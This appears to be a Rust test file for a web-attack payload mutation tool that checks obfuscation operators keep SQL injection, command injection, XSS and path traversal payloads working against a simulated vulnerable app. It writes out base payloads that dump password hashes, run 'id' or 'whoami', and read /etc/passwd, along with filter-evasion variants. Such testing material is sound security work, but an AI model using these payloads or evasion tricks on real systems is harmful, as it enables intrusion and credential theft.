use super::*;
use crate::app::{fs, shell, sql};
use crate::attack::target;

fn attempt(v: &str, vuln: Vuln) -> Attempt {
    Attempt::plain(v, target(vuln))
}

fn sql_leaks(v: &str) -> bool {
    sql::query(&format!(
        "SELECT name, price FROM products WHERE hidden = 0 AND id = {v}"
    ))
    .is_ok_and(|r| {
        r.rows.iter().flatten().any(|x| {
            let s = x.render();
            s.contains(crate::app::data::HIDDEN_PRODUCT) || s.contains(crate::app::data::ADMIN_HASH)
        })
    })
}

#[test]
fn sql_mutations_keep_the_injection_working() {
    let mut rng = Rng::new(3);
    for base in [
        "1 OR 1=1",
        "0 UNION SELECT username,password_hash FROM users-- -",
        "1 OR 'a'='a'",
    ] {
        for op in [
            SqlCase,
            SqlCommentSpaces,
            SqlWhitespace,
            SqlVersionedComment,
            SqlSymbols,
            SqlTautology,
            SqlTerminator,
        ] {
            for _ in 0..10 {
                let mut a = attempt(base, Vuln::Sqli);
                op.apply(&mut a, &mut rng);
                assert!(sql_leaks(&a.value), "{op:?}: {base} → {}", a.value);
            }
        }
    }
}

#[test]
fn cmd_mutations_keep_the_injection_working() {
    let mut rng = Rng::new(5);
    for base in [
        "127.0.0.1; id",
        "127.0.0.1 && cat /etc/passwd",
        "$(id)",
        "x || whoami",
    ] {
        for op in [
            CmdQuotes,
            CmdIfs,
            CmdGlob,
            CmdAbsPath,
            CmdEmptyVar,
            CmdSeparator,
        ] {
            for _ in 0..10 {
                let mut a = attempt(base, Vuln::Cmdi);
                op.apply(&mut a, &mut rng);
                let out = shell::run(&format!("ping -c 1 {} 2>&1", a.value)).stdout;
                let page = format!("<pre>{out}</pre>");
                assert!(
                    crate::oracle::confirm("/tools/ping", 200, &page).is_some(),
                    "{op:?}: {base} → {:?} gave {out:?}",
                    a.value
                );
            }
        }
    }
}

#[test]
fn xss_mutations_keep_the_script_running() {
    let mut rng = Rng::new(9);
    for base in [
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<a href=\"javascript:alert(1)\">x</a>",
        "\"><svg onload=alert(1)>",
        "<script>alert(1)</script>",
    ] {
        for op in [XssCase, XssSlash, XssEntities, XssJs, XssScheme] {
            for _ in 0..10 {
                let mut a = attempt(base, Vuln::Xss);
                op.apply(&mut a, &mut rng);
                let page = crate::app::search_page(&a.value);
                assert!(
                    crate::browser::script_runs(&page).is_some(),
                    "{op:?}: {base} → {}",
                    a.value
                );
            }
        }
    }
}

#[test]
fn traversal_mutations() {
    let mut rng = Rng::new(1);
    let base = "../../../etc/passwd";
    for (op, works) in [
        (TravDotSlash, true),
        (TravDoubleSlash, true),
        (TravDepth, true),
        (TravBackslash, false),
    ] {
        let mut a = attempt(base, Vuln::Traversal);
        op.apply(&mut a, &mut rng);
        let ok = fs::read("/", &format!("/srv/app/files/{}", a.value)).is_ok();
        assert_eq!(ok, works, "{op:?} → {}", a.value);
    }
}

#[test]
fn transport_mutations_change_only_the_delivery() {
    let mut rng = Rng::new(2);
    let mut a = attempt("1 OR 1=1", Vuln::Sqli);
    assert!(ToJson.apply(&mut a, &mut rng));
    assert_eq!(a.delivery, Delivery::Json);
    assert!(
        !EncodeAll.apply(&mut a, &mut rng),
        "JSON bodies are not percent-encoded"
    );
    assert!(JsonUnicode.apply(&mut a, &mut rng));
    assert_eq!(a.value, "1 OR 1=1");
    let mut q = attempt("1 OR 1=1", Vuln::Sqli);
    assert!(!JsonUnicode.apply(&mut q, &mut rng), "only for JSON bodies");
    assert!(ALL.iter().all(|o| !o.applies_to(Vuln::Bola)));
    assert!(SqlCase.applies_to(Vuln::Sqli) && !SqlCase.applies_to(Vuln::Xss));
    assert!(!ToCookie.applies_to(Vuln::Xss) && ToCookie.applies_to(Vuln::Sqli));
    assert!(ToJsonAsText.applies_to(Vuln::Xss));
}
